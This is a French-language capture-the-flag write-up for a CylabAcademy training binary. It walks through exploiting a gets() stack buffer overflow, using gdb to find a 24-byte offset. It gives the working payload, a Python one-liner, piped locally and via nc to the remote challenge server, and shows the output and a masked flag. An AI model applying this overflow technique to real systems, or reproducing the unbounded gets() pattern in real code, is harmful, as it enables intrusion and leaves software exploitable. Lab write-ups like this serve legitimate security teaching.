# Local Target

**Date**: 21/12/26
**Plateforme**: CylabAcademy
**Catégorie** : Reverse Engineering
**Binaire** : `local-target` (ELF 64 bits, sans symboles de debug)
**Fichiers fournis** : `local-target`, `local-target.c`

## 1. Comprendre le code source

```c
char input[16];
int num = 64;

gets(input);

if (num == 65) {
    // affiche flag.txt
}
```

Deux infos clés :
- `input` est un buffer de 16 octets, rempli avec `gets()` — une fonction **non bornée** (elle ne vérifie jamais la taille de ce qu'elle écrit). C'est la faille.
- Pour gagner, il faut que la variable `num` (déclarée juste après `input`) vaille **65** (`0x41`, soit `'A'` en ASCII).

L'idée : comme `gets()` ne s'arrête pas à 16 octets, on peut écrire au-delà du buffer et écraser `num`, qui se trouve juste derrière en mémoire.

## 2. Trouver l'offset exact avec gdb

Le code source donne la taille logique du buffer (16 octets), mais la position réelle en mémoire dépend de l'organisation de la pile faite par le compilateur. On vérifie donc avec gdb.

```bash
gdb -q local-target
(gdb) disassemble main
```

Deux lignes importantes dans le désassemblage :

```asm
mov DWORD PTR [rbp-0x8],0x40      ; num = 64, stocké à rbp-0x8
lea rax,[rbp-0x20]                 ; adresse du buffer, rbp-0x20
mov rdi,rax
call gets@plt
...
cmp DWORD PTR [rbp-0x8],0x41       ; comparaison num == 65
```

- Le **buffer** commence à `rbp-0x20`.
- La **variable `num`** est à `rbp-0x8`.

La distance entre les deux donne l'offset à atteindre avant d'écraser `num` :

```
distance = (-0x8) - (-0x20) = 0x18 = 24 (décimal)
```

Schéma de la pile :

```
rbp-0x20 ┌──────────────┐  ← début du buffer (rempli par gets)
         │ 24 octets    │
         │ de remplissage│
rbp-0x8  ├──────────────┤  ← ici commence "num"
         │ num (4 o)    │
rbp      ├──────────────┤
```

Donc : il faut **24 octets de bourrage**, puis les 4 octets qui écraseront `num`.

## 3. Construire le payload

`num` est un `int` de 4 octets, et x86_64 est **little-endian** : l'octet de poids faible s'écrit en premier. Pour que `num == 65` (`0x00000041`), les 4 octets à envoyer sont `\x41\x00\x00\x00`.

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*24 + b'\x41\x00\x00\x00\n')" | ./local-target
```

Résultat en local :

```
Enter a string:
num is 65
You win!
Cannot open file.
```

`num is 65` et `You win!` confirment que l'overflow fonctionne. Le `Cannot open file.` est normal : `flag.txt` n'existe que sur le serveur distant, pas en local.

## 4. Rejouer sur le serveur distant

```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*24 + b'\x41\x00\x00\x00\n')" | nc chatelaine.cylabacademy.net 45869
```

```
Enter a string:
num is 65
You win!
academy{******************}
```

## Résumé de la méthode

1. Repérer la fonction d'entrée non bornée (`gets`) et la condition à satisfaire (`num == 65`).
2. Désassembler avec gdb pour connaître les offsets réels sur la pile (`rbp-0x20` et `rbp-0x8`).
3. Calculer la distance entre le début du buffer et la variable cible → 24 octets de bourrage.
4. Écrire la valeur cible en little-endian juste après le bourrage.
5. Valider en local, puis rejouer le même payload sur le service distant pour récupérer le flag.
